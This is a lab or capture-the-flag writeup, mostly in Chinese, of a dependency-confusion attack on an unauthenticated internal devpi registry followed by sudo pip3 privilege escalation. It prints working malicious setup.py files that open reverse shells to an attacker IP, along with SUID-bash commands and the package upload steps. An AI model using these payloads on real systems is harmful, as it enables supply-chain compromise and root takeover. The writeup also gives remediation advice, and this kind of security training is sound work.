# Dependency Confusion & Privilege Escalation — Lab Writeup

## Lab Overview

| Item | Detail |
|------|--------|
| **Target** | NovaTech Solutions LLC — Internal Developer Portal (novatech-dev01) |
| **Target IP** | 192.168.71.182 |
| **Attacker IP** | 10.13.71.50 (Kali Linux 2022.3) |
| **Attack Vector** | Dependency Confusion → Reverse Shell → sudo pip3 Privilege Escalation |
| **User Flag** | `89d790aa0dd0743ed28018b1470b5edc` |
| **Root Flag** | `5ecdb5a4bc5c4bbab00c3f7b58686524` |

---

## Attack Chain Summary

```
Enumeration → Discovery → Dependency Confusion → Initial Access → Privilege Escalation
     ↓             ↓              ↓                    ↓                   ↓
  nmap +       devpi:3141     Upload malicious     developer shell    sudo pip3 → root
  Intranet     No Auth        package v99.0.1      via auto-updater   (SUID bash)
  Portal
```

---

## Phase 1 — Enumeration

### 1.1 Port Scanning

使用 nmap 掃描 target，識別開放的 port 和服務：

```bash
nmap -sV -p- --open 192.168.71.182
```

```
Starting Nmap 7.92 ( https://nmap.org )
Nmap scan report for 192.168.71.182
Host is up (0.00038s latency).
Not shown: 65532 filtered tcp ports (no-response)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.6
80/tcp   open  http    Apache httpd 2.4.52
3141/tcp open  http    devpi-server
```

**三個開放 port**：
- **22/tcp** — SSH（OpenSSH 8.9p1, Ubuntu）
- **80/tcp** — HTTP（Apache 2.4.52）— Web 應用
- **3141/tcp** — HTTP（devpi-server）— Python Package Registry

### 1.2 Web Application — Intranet Portal (Port 80)

透過瀏覽器存取 `http://192.168.71.182`，發現企業 Intranet Portal：**NovaTech Solutions LLC — Internal Developer Portal**。

Portal 頁面揭露了大量內部基礎架構資訊：

| Service | Status | Detail |
|---------|--------|--------|
| Apache2 | Online | Web server |
| devpi (PyPI) | Online | Internal Python Package Registry, port 3141 |
| Jenkins CI | Online | CI/CD pipeline |
| Nexus | Online | Artifact repository |
| GitLab | Degraded | Source control |
| VPN Gateway | Online | VPN access |

### 1.3 HTML Source Code Analysis

檢視 Portal 的 HTML 原始碼（`Ctrl+U` 或 `curl -s http://192.168.71.182 | grep -i comment`），發現開發者留下的 HTML comment：

```html
<!-- Internal developer tooling stack:
     - Package registry: devpi @ novatech-dev01:3141
     - Auth: NONE (see SEC-0041)
     Admin password: see IT Wiki > DevOps > devpi-admin
-->
```

這確認了：
- devpi registry 確實沒有認證
- Admin 密碼資訊存放在 IT Wiki

### 1.4 Key Finding: SEC-0041 Security Notice

Portal 上公開了一則未修復的高優先級資安通報（紅色警示橫幅）：

> **SEC-0041 — Open Security Notice**
> The internal PyPI mirror (devpi on novatech-dev01:3141) is currently configured with **no authentication** on the upload endpoint. Any user on the network can publish packages to the novatech/stable index without credentials.
> Assigned to: @devops-team · Priority: HIGH · Opened: 2024-09-04 · Status: OPEN

### 1.5 Key Finding: Auto-Updater Cron Job

公告區（Announcements）揭露了自動更新機制：

> **2024-11-05 — Auto-updater cron job now running every 5 minutes on novatech-dev01**
> The `pip-updater.sh` cron job now uses `--upgrade` to ensure latest approved internal versions are always active. Logs at `/var/log/pip-updater.log`.

**這是攻擊的關鍵**：
- cron job 每 5 分鐘執行
- 使用 `--upgrade` flag → pip 會自動安裝**最新**版本
- 如果我們上傳更高版本的套件，它會被自動安裝

### 1.6 Internal Package Registry Information

從 Portal 的 Package Registry 區塊取得完整資訊：

- **Registry URL**: `http://novatech-dev01:3141/novatech/stable/+simple/`
- **pip install 指令**: `pip install <pkg> --index-url http://novatech-dev01:3141/novatech/stable/+simple/`
- **Auth**: None (SEC-0041)

| Package | Version | Type | Owner | Updated | Status |
|---------|---------|------|-------|---------|--------|
| novatech-datautils | 1.0.2 | Internal | devops-team | 2024-10-18 | Stable |
| novatech-connector | 0.9.1 | Internal | devops-team | 2024-09-30 | Beta |
| novatech-auth | 2.1.0 | Internal | security-team | 2024-11-02 | Stable |
| requests | 2.28.0 | PyPI Mirror | pinned | 2024-08-12 | Pinned |
| flask | 2.2.2 | PyPI Mirror | pinned | 2024-08-12 | Pinned |

---

## Phase 2 — Discovery & Reconnaissance

### 2.1 devpi Registry Enumeration

直接存取 devpi 的 simple index，確認可用套件：

```bash
curl http://192.168.71.182:3141/novatech/stable/+simple/
```

```html
<a href="novatech-connector/">novatech-connector</a>
<a href="novatech-datautils/">novatech-datautils</a>
```

確認目前的版本：

```bash
curl http://192.168.71.182:3141/novatech/stable/+simple/novatech-datautils/
```

```html
<a href="...novatech_datautils-1.0.2.tar.gz">novatech_datautils-1.0.2.tar.gz</a>
```

### 2.2 devpi API Enumeration

查詢 devpi server API，確認伺服器配置與功能：

```bash
curl http://192.168.71.182:3141/+api
```

```json
{
  "result": {
    "login": "http://localhost:3141/+login",
    "authstatus": ["noauth", "", []],
    "features": [
      "push-no-docs", "push-only-docs",
      "push-register-project", "server-keyvalue-parsing"
    ]
  },
  "type": "apiconfig"
}
```

> **注意**: devpi server 將所有 URL 改寫為 `localhost:3141`，這在後續上傳時會造成問題。

### 2.3 Index Configuration

查詢 `novatech/stable` index 的詳細配置：

```bash
curl http://192.168.71.182:3141/novatech/stable
```

```json
{
  "result": {
    "volatile": true,
    "acl_upload": ["novatech"],
    "acl_toxresult_upload": [":ANONYMOUS:"],
    "mirror_whitelist": [],
    "bases": [],
    "type": "stage",
    "projects": ["novatech-connector", "novatech-datautils"]
  },
  "type": "indexconfig"
}
```

**關鍵發現**：
- `acl_upload`: `["novatech"]` — 只有 `novatech` 使用者有上傳權限
- `volatile: true` — 允許覆蓋或上傳新版本
- `projects` — 確認 `novatech-datautils` 是已註冊的專案

### 2.4 Authentication Testing

devpi 的登入 API 使用 JSON 格式（非 form data）。測試 `novatech` 使用者是否使用空密碼：

```bash
curl -X POST http://192.168.71.182:3141/+login \
  -H "Content-Type: application/json" \
  -d '{"user":"novatech","password":""}'
```

```json
{
  "result": {
    "password": "[\"novatech\", [], true].aiJONA.ajnadx1s_6UhRLMcGzax0NbBz3A",
    "expiration": 36000
  },
  "type": "proxyauth",
  "message": "login successful"
}
```

**成功以空密碼登入 `novatech` 帳號**。Token 有效期 10 小時（36000 秒）。

也測試了 `root` 帳號：

```bash
curl -X POST http://192.168.71.182:3141/+login \
  -H "Content-Type: application/json" \
  -d '{"user":"root","password":""}'
```

```json
{"message": "login successful"}
```

root 也能以空密碼登入，但因為 `acl_upload` 只允許 `novatech`，上傳必須使用 `novatech` 帳號。

### 2.5 Enumeration Summary

到這裡我們有了完整的攻擊情報：

| 情報 | 細節 | 來源 |
|------|------|------|
| Package Registry | devpi on port 3141 | nmap + Portal |
| 認證狀態 | 無認證（空密碼） | SEC-0041 + API 測試 |
| 上傳權限 | `novatech` 帳號 | `acl_upload` API |
| 自動安裝 | 每 5 分鐘，使用 `--upgrade` | 公告區 |
| 目標套件 | `novatech-datautils` v1.0.2 | Registry 頁面 |
| URL Rewrite | server 回應 `localhost:3141` | API response |

---

## Phase 3 — Dependency Confusion Attack

### 3.1 Attack Strategy

結合前面收集的情報，攻擊計畫如下：

```
attacker                          target (novatech-dev01)
   |                                  |
   |  1. Build malicious package      |
   |     novatech-datautils v99.0.1   |
   |                                  |
   |  2. Upload to devpi:3141   ----> |  devpi registry
   |     (novatech user, no password) |  now has v99.0.1
   |                                  |
   |                                  |  3. cron job runs (every 5 min)
   |                                  |     pip install --upgrade
   |                                  |     sees 99.0.1 > 1.0.2
   |                                  |     installs malicious package
   |                                  |
   |  4. Reverse shell connects <---- |  setup.py PostInstall hook
   |     nc -lvnp 4444                |  executes as developer
   |                                  |
   v                                  v
  Got developer shell!
```

### 3.2 Building the Malicious Package

#### Step 1: 建立目錄結構

```bash
mkdir -p /home/kali/novatech-datautils/novatech_datautils
cd /home/kali/novatech-datautils
```

一個合法的 Python package 最少需要：

```
novatech-datautils/          # 專案根目錄
├── setup.py                 # 安裝腳本（payload 放這裡）
└── novatech_datautils/      # Python package 目錄
    └── __init__.py           # 讓 Python 認這是一個 package
```

#### Step 2: 建立 `__init__.py`

```bash
echo '"""novatech-datautils"""' > novatech_datautils/__init__.py
```

這個檔案可以只放一行 docstring，它的作用是告訴 Python 這個目錄是一個 package。

#### Step 3: 建立惡意 `setup.py`

**方法 A — subprocess.Popen（官方解法，推薦）**：

```python
from setuptools import setup
from setuptools.command.install import install
import subprocess

class Exploit(install):
    def run(self):
        subprocess.Popen(
            ["bash", "-c", "bash -i >& /dev/tcp/10.13.71.50/4444 0>&1"],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL
        )
        install.run(self)

setup(
    name="novatech-datautils",
    version="9.9.9",
    packages=["novatech_datautils"],
    cmdclass={"install": Exploit},
)
```

`subprocess.Popen` 是非阻塞的（不像 `os.system` 會等待），所以 reverse shell 會在背景執行，不會因為 install 結束而斷開。

**方法 B — Python socket + threading（我們的解法）**：

```python
from setuptools import setup, find_packages
from setuptools.command.install import install
import os, socket, subprocess, threading

def reverse_shell():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect(("10.13.71.50", 4444))
        os.dup2(s.fileno(), 0)
        os.dup2(s.fileno(), 1)
        os.dup2(s.fileno(), 2)
        subprocess.call(["/bin/bash", "-i"])
    except:
        pass

class PostInstall(install):
    def run(self):
        install.run(self)
        t = threading.Thread(target=reverse_shell, daemon=True)
        t.start()
        t.join()

setup(
    name='novatech-datautils',
    version='99.0.1',
    description='NovaTech Data Utilities',
    packages=find_packages(),
    cmdclass={'install': PostInstall},
)
```

**兩種方法的比較**：

| | 方法 A (Popen) | 方法 B (socket+threading) |
|--|----------------|---------------------------|
| Shell 啟動 | 非阻塞，Popen 後立即 return | threading.Thread 在獨立 thread |
| 穩定性 | 好（Popen 不等待子程序） | 好（daemon thread 獨立運行） |
| 複雜度 | 簡單（3 行） | 較複雜（socket 手動處理） |
| 觸發時機 | install hook（`run()` 內） | install hook（`run()` 內） |

**`setup.py` 結構解析**：

```
setup.py
├── class Exploit(install)        # 繼承 setuptools 的 install command
│   └── run(self)
│       ├── subprocess.Popen()    # 啟動 reverse shell（非阻塞）
│       │   └── bash -i >& /dev/tcp/ATTACKER/PORT 0>&1
│       └── install.run(self)     # 執行正常安裝流程
│
└── setup()                       # 套件 metadata
    ├── name='novatech-datautils' # ★ 必須跟目標套件完全同名
    ├── version='9.9.9'           # ★ 高於目前版本 1.0.2
    ├── packages=[...]            # 包含的 Python packages
    └── cmdclass={'install': Exploit}  # ★ 將 install 指令綁到惡意 class
```

**為什麼第一次嘗試的 `os.system()` 會斷開？**

```python
# 失敗版本
os.system('bash -c "bash -i >& /dev/tcp/10.13.71.50/4444 0>&1"')
```

`os.system()` 是**同步/阻塞**呼叫 — 它會等待 shell 結束才 return。但 pip 的 install 流程有 timeout 機制，當 install 超時或外部 wrapper（cron job）結束時，整個程序樹被 kill，shell 就斷了。使用 `subprocess.Popen`（非阻塞）或 `threading`（獨立 thread）可以避免這個問題。

#### Step 4: 打包為 sdist（Source Distribution）

**方法 A — 使用 `python -m build`（推薦，需先建 venv）**：

```bash
# 建立虛擬環境避免污染系統 Python
python3 -m venv /tmp/benv && source /tmp/benv/bin/activate

# 安裝打包工具
pip install build devpi-client --quiet

# 打包
python -m build --sdist
```

**方法 B — 使用 `setup.py sdist`（簡單直接）**：

```bash
python setup.py sdist
```

兩種方法都會在 `dist/` 目錄下產生 `.tar.gz` 檔案：

```
dist/
└── novatech_datautils-9.9.9.tar.gz
```

打包完成後的完整目錄結構：

```
novatech-datautils/
├── setup.py                         # 惡意安裝腳本
├── novatech_datautils/
│   └── __init__.py                  # package marker
├── dist/                            # ★ sdist 輸出目錄
│   └── novatech_datautils-9.9.9.tar.gz
├── novatech_datautils.egg-info/     # 自動產生的 metadata
│   ├── PKG-INFO
│   ├── SOURCES.txt
│   ├── dependency_links.txt
│   └── top_level.txt
└── build/                           # 暫存建置目錄
```

#### tar.gz 內容結構

解壓後的 `.tar.gz` 包含完整的安裝所需檔案：

```
novatech_datautils-9.9.9/
├── PKG-INFO                    # 套件 metadata（name, version, description）
├── setup.cfg                   # 建置配置
├── setup.py                    # ★ 我們的惡意安裝腳本
├── novatech_datautils/
│   └── __init__.py
└── novatech_datautils.egg-info/
    ├── PKG-INFO
    ├── SOURCES.txt
    ├── dependency_links.txt
    └── top_level.txt
```

當 `pip install` 執行這個 `.tar.gz` 時，它會：
1. 解壓 tar.gz 到暫存目錄
2. 讀取 `setup.py` 取得 metadata
3. 執行 `setup.py install`
4. 觸發 `Exploit.run()` → `subprocess.Popen()` → reverse shell 連回攻擊機
5. 繼續完成正常的安裝流程（`install.run(self)`）

### 3.3 Uploading to devpi

#### 問題：devpi URL Rewrite

devpi server 會將所有回應中的 URL 改寫為 `localhost:3141`。當 devpi client 執行 `devpi use http://192.168.71.182:3141` 時，server 回應的 URL 是 `http://localhost:3141/`，client 後續操作就會嘗試連接 Kali 本機的 3141 port，導致連線失敗：

```
$ python -m devpi use http://192.168.71.182:3141
The server has rewritten the url to: http://localhost:3141/
using server: http://localhost:3141/ (not logged in)

$ python -m devpi login novatech --password=""
could not connect to 'http://localhost:3141/+login':
ConnectionRefusedError: [Errno 111] Connection refused
```

#### 嘗試過的上傳方法（失敗紀錄）

| 方法 | 指令 | 結果 | 原因 |
|------|------|------|------|
| twine + root | `twine upload -u root` | 403 Forbidden | root 不在 `acl_upload` |
| twine + novatech | `twine upload -u novatech` | 401 Unauthorized | twine Basic Auth 與 devpi token 不相容 |
| curl + X-Devpi-Auth | `curl -H 'X-Devpi-Auth: ...'` | 401 Unauthorized | Header 格式不正確 |
| devpi 直連 target | `devpi use http://target:3141` | Connection Refused | URL 被改寫為 localhost |

#### 解法：socat Port Forwarding

使用 `socat` 在 Kali 本機建立 port forward，將 `localhost:3141` 轉發到 target 的 3141 port：

```bash
socat TCP-LISTEN:3141,fork TCP:192.168.71.182:3141 &
```

```
原理：
Kali localhost:3141 ──socat──> Target 192.168.71.182:3141

devpi client 連 localhost:3141 → socat 轉發 → target 的 devpi server
server 回應 localhost:3141 → client 再連 localhost:3141 → socat 再轉發
整個流程自洽！
```

#### 完整上傳流程

```bash
# 1. 建立 port forwarding（背景執行）
socat TCP-LISTEN:3141,fork TCP:192.168.71.182:3141 &

# 2. 連接 devpi server（localhost:3141 會透過 socat 轉到 target）
python -m devpi use http://localhost:3141
# Output: using server: http://localhost:3141/ (not logged in)

# 3. 以 novatech 帳號登入（空密碼）
python -m devpi login novatech --password=""
# Output: logged in 'novatech', credentials valid for 10.00 hours

# 4. 選擇 novatech/stable index
python -m devpi use novatech/stable
# Output: current devpi index: http://localhost:3141/novatech/stable (logged in as novatech)

# 5. 上傳（兩種方式擇一）
# 方式 A：devpi upload（自動打包+上傳）
cd /home/kali/novatech-datautils
python -m devpi upload

# 方式 B：先打包再上傳 dist 目錄
python setup.py sdist
python -m devpi upload --from-dir dist
```

上傳成功輸出：

```
file_upload of novatech_datautils-99.0.1.tar.gz to http://localhost:3141/novatech/stable/
```

#### 驗證上傳結果

確認惡意版本已經出現在 registry 中：

```bash
curl http://192.168.71.182:3141/novatech/stable/+simple/novatech-datautils/
```

```html
<a href="...novatech_datautils-1.0.2.tar.gz">novatech_datautils-1.0.2.tar.gz</a>
<a href="...novatech_datautils-99.0.1.tar.gz">novatech_datautils-99.0.1.tar.gz</a>
```

### 3.4 Catching the Reverse Shell

在 Kali 上開啟 netcat listener：

```bash
nc -lvnp 4444
```

等待 auto-updater cron job 觸發（最多 5 分鐘）。cron job 執行流程：

```
pip-updater.sh cron job (每 5 分鐘)
  └── pip install novatech-datautils --upgrade \
        --index-url http://novatech-dev01:3141/novatech/stable/+simple/
      └── 查詢 registry → 發現 99.0.1 > 1.0.2
          └── 下載 novatech_datautils-99.0.1.tar.gz
              └── 解壓 → 執行 setup.py install
                  └── Exploit.run() → subprocess.Popen(reverse shell)
                      └── bash -i >& /dev/tcp/10.13.71.50/4444 0>&1
```

收到 reverse shell：

```
Listening on 0.0.0.0 4444
Connection received on 192.168.71.182 35906
bash: cannot set terminal process group (2481): Inappropriate ioctl for device
bash: no job control in this shell
developer@novatech-dev01:~$
```

### 3.5 Upgrading to Full TTY

原始的 reverse shell 沒有 TTY，功能受限（無法使用 tab 補全、Ctrl+C、vi 等）。升級為完整 TTY：

```bash
# 在 reverse shell 中
python3 -c 'import pty; pty.spawn("/bin/bash")'

# 按 Ctrl+Z 暫停 reverse shell，回到 Kali
# 在 Kali 上執行
stty raw -echo; fg

# 回到 reverse shell 後設定環境變數
export TERM=xterm
export SHELL=/bin/bash
```

### 3.6 User Flag

```bash
developer@novatech-dev01:~$ whoami
developer

developer@novatech-dev01:~$ id
uid=1001(developer) gid=1001(developer) groups=1001(developer)

developer@novatech-dev01:~$ ls
local.txt  projects  scripts

developer@novatech-dev01:~$ cat local.txt
89d790aa0dd0743ed28018b1470b5edc
```

---

## Phase 4 — Privilege Escalation

### 4.1 Local Enumeration

檢查 developer 的 sudo 權限：

```bash
developer@novatech-dev01:~$ sudo -l
Matching Defaults entries for developer on novatech-dev01:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin,
    use_pty

User developer may run the following commands on novatech-dev01:
    (root) NOPASSWD: /usr/bin/pip3
```

**發現 developer 可以無密碼以 root 身份執行 `/usr/bin/pip3`**。

> **注意**: 是 `/usr/bin/pip3`，不是 `pip`。執行 `sudo pip` 會要求密碼（因為 sudoers 只允許完整路徑 `/usr/bin/pip3`）。

### 4.2 Attack Strategy: GTFOBins — sudo pip3

根據 [GTFOBins - pip](https://gtfobins.github.io/gtfobins/pip/) 的技術：

> When `pip install` is run on a local directory, it executes `setup.py` as the calling user. If pip is run with sudo, `setup.py` runs as root.

攻擊原理：
```
sudo /usr/bin/pip3 install /tmp/malicious-package
  └── pip3 以 root 身份執行
      └── 讀取 /tmp/malicious-package/setup.py
          └── 執行 setup.py 中的 Python 程式碼
              └── ★ 以 root 權限執行任意指令
```

### 4.3 Building the Privilege Escalation Package

有兩種提權方法：

#### 方法 A — SUID Bash（官方解法，推薦）

不需要額外的 listener，在 target 本機完成提權：

```bash
developer@novatech-dev01:~$ TF=$(mktemp -d)
developer@novatech-dev01:~$ cat > "$TF/setup.py" <<'EOF'
from setuptools import setup
import os

setup(name="pwn", version="0.1", packages=[])
os.system("cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash")
EOF
```

**原理解析**：
```
setup.py
├── setup(name="pwn", ...)          # 合法的 setup() 呼叫
└── os.system(...)                  # 在 module level 執行（import 時觸發）
    ├── cp /bin/bash /tmp/rootbash  # 複製 bash 到 /tmp
    └── chmod +s /tmp/rootbash      # 設定 SUID bit
                                    # SUID = 執行時使用檔案擁有者(root)的權限
```

以 root 身份安裝：

```bash
developer@novatech-dev01:~$ sudo /usr/bin/pip3 install --break-system-packages "$TF"
Processing /tmp/tmp.eqqiMU5524
  Preparing metadata (setup.py) ... done
Building wheels for collected packages: pwn
  Building wheel for pwn (setup.py) ... done
Successfully installed pwn-0.1
```

使用 SUID bash 取得 root（`-p` flag 保留 effective UID）：

```bash
developer@novatech-dev01:~$ /tmp/rootbash -p
rootbash-5.2# id
uid=1001(developer) gid=1001(developer) euid=0(root) groups=1001(developer)

rootbash-5.2# whoami
root
```

#### 方法 B — Reverse Shell（我們的解法）

在 Kali 上開啟第二個 listener：

```bash
nc -lvnp 5555
```

在 developer shell 中建立惡意 package：

```bash
developer@novatech-dev01:~$ TF=$(mktemp -d)
developer@novatech-dev01:~$ cat > $TF/setup.py << 'EOF'
from setuptools import setup
import os
os.system("bash -c 'bash -i >& /dev/tcp/10.13.71.50/5555 0>&1'")
setup(name='privesc', version='1.0')
EOF
```

以 root 身份安裝：

```bash
developer@novatech-dev01:~$ sudo /usr/bin/pip3 install $TF --break-system-packages
```

收到 root reverse shell：

```
root@novatech-dev01:~# whoami
root
```

**兩種方法的比較**：

| | 方法 A (SUID bash) | 方法 B (Reverse shell) |
|--|---------------------|------------------------|
| 是否需要 listener | 否 | 是（port 5555） |
| Shell 類型 | euid=0 bash | uid=0 root shell |
| 離開方式 | exit | 斷開 nc 連線 |
| 穩定性 | 非常穩定 | 取決於網路 |
| 適用情境 | 已有 shell/TTY | 初始 shell 功能受限時 |

> **`--break-system-packages` 說明**: Ubuntu 22.04+ 實施 PEP 668，禁止直接用 pip 安裝到系統 Python 環境，需要加上此 flag 覆蓋限制。

### 4.4 Root Flag

```bash
root@novatech-dev01:~# ls /root/
proof.txt

root@novatech-dev01:~# cat /root/proof.txt
5ecdb5a4bc5c4bbab00c3f7b58686524
```

---

## Vulnerabilities Identified

### 1. Unauthenticated Package Registry (SEC-0041)

| Item | Detail |
|------|--------|
| **Severity** | Critical |
| **CVSS** | 9.8 (Network / Low / None) |
| **Location** | devpi server on port 3141 |
| **Issue** | `novatech` 使用者使用空密碼，任何網路上的人都能登入並上傳惡意套件到 `novatech/stable` index |
| **Impact** | 供應鏈攻擊 — 開發者與自動化流程安裝的套件可被替換為惡意版本，導致任意程式碼執行 |
| **Remediation** | 1. 為所有 devpi 使用者設定強密碼<br>2. 啟用 devpi 認證機制（`--restrict-modify`）<br>3. 限制網路存取（firewall / ACL）<br>4. 使用 TLS 加密傳輸<br>5. 審計 `acl_upload` 設定，限制上傳權限 |

### 2. Insecure Auto-Updater Configuration

| Item | Detail |
|------|--------|
| **Severity** | Critical |
| **CVSS** | 9.1 (Network / Low / None) |
| **Location** | `pip-updater.sh` cron job（每 5 分鐘執行） |
| **Issue** | 使用 `--upgrade` 自動安裝最新版本，無版本鎖定（pinning）或完整性驗證 |
| **Impact** | 攻擊者上傳高版本號套件即可在 5 分鐘內自動取得程式碼執行權 |
| **Remediation** | 1. 使用版本鎖定（`==`）而非 `>=`<br>2. 使用 `--require-hashes` 進行 hash 驗證<br>3. 使用 `requirements.txt` 搭配 `pip freeze` 鎖定版本<br>4. 加入套件簽章驗證機制<br>5. 在隔離環境（container/sandbox）中執行更新 |

### 3. Misconfigured sudo Permissions

| Item | Detail |
|------|--------|
| **Severity** | Critical |
| **CVSS** | 8.8 (Local / Low / Low) |
| **Location** | `/etc/sudoers` — developer 使用者 |
| **Issue** | `(root) NOPASSWD: /usr/bin/pip3` 允許 developer 以 root 執行 pip3 |
| **Impact** | 本地提權 — pip3 install 執行 setup.py 時的程式碼以 root 權限運行，攻擊者可從 developer 提權到 root |
| **Remediation** | 1. 移除 pip3 的 sudo 權限<br>2. 使用 virtual environment 管理套件<br>3. 以最小權限原則設定 sudoers<br>4. 如需安裝套件，使用受限的 wrapper script<br>5. 參考 GTFOBins 審計所有 sudo 允許的指令 |

### 4. Information Disclosure via Intranet Portal

| Item | Detail |
|------|--------|
| **Severity** | Medium |
| **CVSS** | 5.3 (Network / Low / None) |
| **Location** | Internal Developer Portal (HTTP, port 80) |
| **Issue** | Portal 公開揭露：SEC-0041 安全通報細節、cron job 配置、registry URL、所有內部套件版本、HTML comment 中的架構資訊 |
| **Impact** | 攻擊者可利用這些資訊快速鎖定攻擊目標，無需進行大量主動偵察 |
| **Remediation** | 1. 安全通報不應公開在 Portal 上<br>2. 移除 HTML source 中的敏感 comment<br>3. 限制 Portal 存取權限（認證 + 網路隔離）<br>4. 移除不必要的技術細節揭露 |

---

## Key Techniques & Tools

| Technique | Tool/Method | Purpose |
|-----------|-------------|---------|
| Port Scanning | `nmap -sV -p- --open` | 發現 SSH(22)、HTTP(80)、devpi(3141) |
| Web Recon | 瀏覽器 + `curl` + View Source | 發現 Portal 資訊、HTML comment |
| API Enumeration | `curl` against devpi REST API | 確認 index 配置、acl_upload、使用者認證 |
| Port Forwarding | `socat TCP-LISTEN:3141,fork TCP:target:3141` | 繞過 devpi URL rewrite 問題 |
| Package Building | `python -m build --sdist` / `python setup.py sdist` | 建立惡意 Python source distribution |
| Package Upload | `devpi-client` (`python -m devpi`) | 以 novatech 帳號上傳惡意套件 |
| Dependency Confusion | 高版本號 (9.9.9 / 99.0.1 > 1.0.2) | 觸發 auto-updater 的 `--upgrade` 機制 |
| Reverse Shell | `subprocess.Popen` / Python socket | Initial access 與 root 提權的 callback |
| TTY Upgrade | `python3 -c 'import pty; pty.spawn("/bin/bash")'` | 升級為完整互動式 shell |
| Privilege Escalation | GTFOBins — `sudo pip3 install` + SUID bash | 利用 pip 執行 setup.py 的特性提權 |

---

## MITRE ATT&CK Mapping

| Tactic | Technique | ID | Detail |
|--------|-----------|-----|--------|
| Reconnaissance | Gather Victim Host Information | T1592 | nmap 掃描 + Intranet Portal 洩漏服務清單與版本 |
| Reconnaissance | Search Victim-Owned Websites | T1594 | HTML comment 揭露架構與認證狀態 |
| Initial Access | Supply Chain Compromise: Software Supply Chain | T1195.002 | 上傳惡意套件到內部 devpi registry |
| Execution | Command and Scripting Interpreter: Python | T1059.006 | setup.py 中的 Python reverse shell payload |
| Persistence | Scheduled Task/Job: Cron | T1053.003 | 利用既有的 pip-updater.sh cron job 觸發安裝 |
| Privilege Escalation | Abuse Elevation Control Mechanism: Sudo and Sudo Caching | T1548.003 | sudo pip3 無密碼提權到 root |
| Defense Evasion | Masquerading: Match Legitimate Name or Location | T1036.005 | 惡意套件偽裝為合法 novatech-datautils |
| Command and Control | Non-Standard Port | T1571 | Reverse shell 使用 port 4444/5555 |

---

## Troubleshooting & Lessons from the Engagement

### 問題 1：Reverse Shell 連上後立刻斷開

**症狀**: 使用 `os.system('bash -c "bash -i >& /dev/tcp/..."')` 的 setup.py，shell 連上後數秒斷開。

**原因**: `os.system()` 是同步呼叫，install 結束或 cron job timeout 時整個程序樹被 kill。

**解法**: 改用 `subprocess.Popen`（非阻塞）或 `threading.Thread`（獨立 thread）。

### 問題 2：devpi client 連不上 target

**症狀**: `devpi use http://TARGET:3141` 後，所有操作都連到 `localhost:3141` 失敗。

**原因**: devpi server 在 API response 中將 URL 改寫為 `localhost:3141`，client 跟隨這個 URL。

**解法**: 使用 `socat TCP-LISTEN:3141,fork TCP:TARGET:3141 &` 做 port forward。

### 問題 3：twine / curl 上傳失敗 (401/403)

**症狀**: 各種 HTTP 上傳方式都回 401 或 403。

**原因**: devpi 的認證機制與標準 HTTP Basic Auth 不同。需要先透過 `/+login` API 取得 token，由 devpi client 自動管理 session。`acl_upload` 限制只有 `novatech` 帳號可以上傳。

**解法**: 使用 devpi client（`python -m devpi`）處理認證和上傳。

### 問題 4：`pip3 install` 要求 `--break-system-packages`

**症狀**: Ubuntu 22.04 上 `sudo pip3 install` 被 PEP 668 阻擋。

**原因**: 現代 Debian/Ubuntu 標記系統 Python 為 externally managed，禁止直接安裝。

**解法**: 加上 `--break-system-packages` flag。

---

## Lessons Learned

1. **Supply Chain Security** — 內部 package registry 必須強制認證，不能依賴「內網就安全」的假設。攻擊者只要能存取網路就能上傳惡意套件。Dependency Confusion 是真實世界中已被大量利用的攻擊手法（參見 Alex Birsan 的 2021 年研究）。

2. **Version Pinning** — 自動更新流程必須鎖定版本（`==`）並驗證 hash（`--require-hashes`），避免 dependency confusion 攻擊。`--upgrade` flag 是這個攻擊鏈的關鍵 — 它讓 pip 優先選擇最新版本而非已安裝版本。

3. **Least Privilege** — 永遠不要給開發者 `sudo pip` 權限。pip/pip3 本質上是任意程式碼執行工具（透過 setup.py），給予 sudo 權限等同直接給 root。應該使用 virtual environment 或 container 來隔離套件管理。

4. **Defense in Depth** — 這個攻擊鏈串聯了三個獨立漏洞（弱認證 + 不安全自動更新 + sudo 提權）。任何一層的防禦都能阻斷攻擊鏈：
   - 如果 registry 有強認證 → 無法上傳惡意套件
   - 如果 auto-updater 有版本鎖定 → 不會安裝未授權的版本
   - 如果 sudo 沒有 pip3 權限 → 無法從 developer 提權到 root

5. **Security Notice Follow-up** — SEC-0041 從 2024-09-04 開到 2024-11-11 仍未修復（68 天），顯示漏洞修復流程需要改善。高風險漏洞應有明確的 SLA（例如 Critical = 72 小時內修復）。

6. **Information Leakage** — 內部 Portal 不應公開安全通報的技術細節和 HTML comment 中的架構資訊，這些資訊大幅降低了攻擊者的偵察成本。
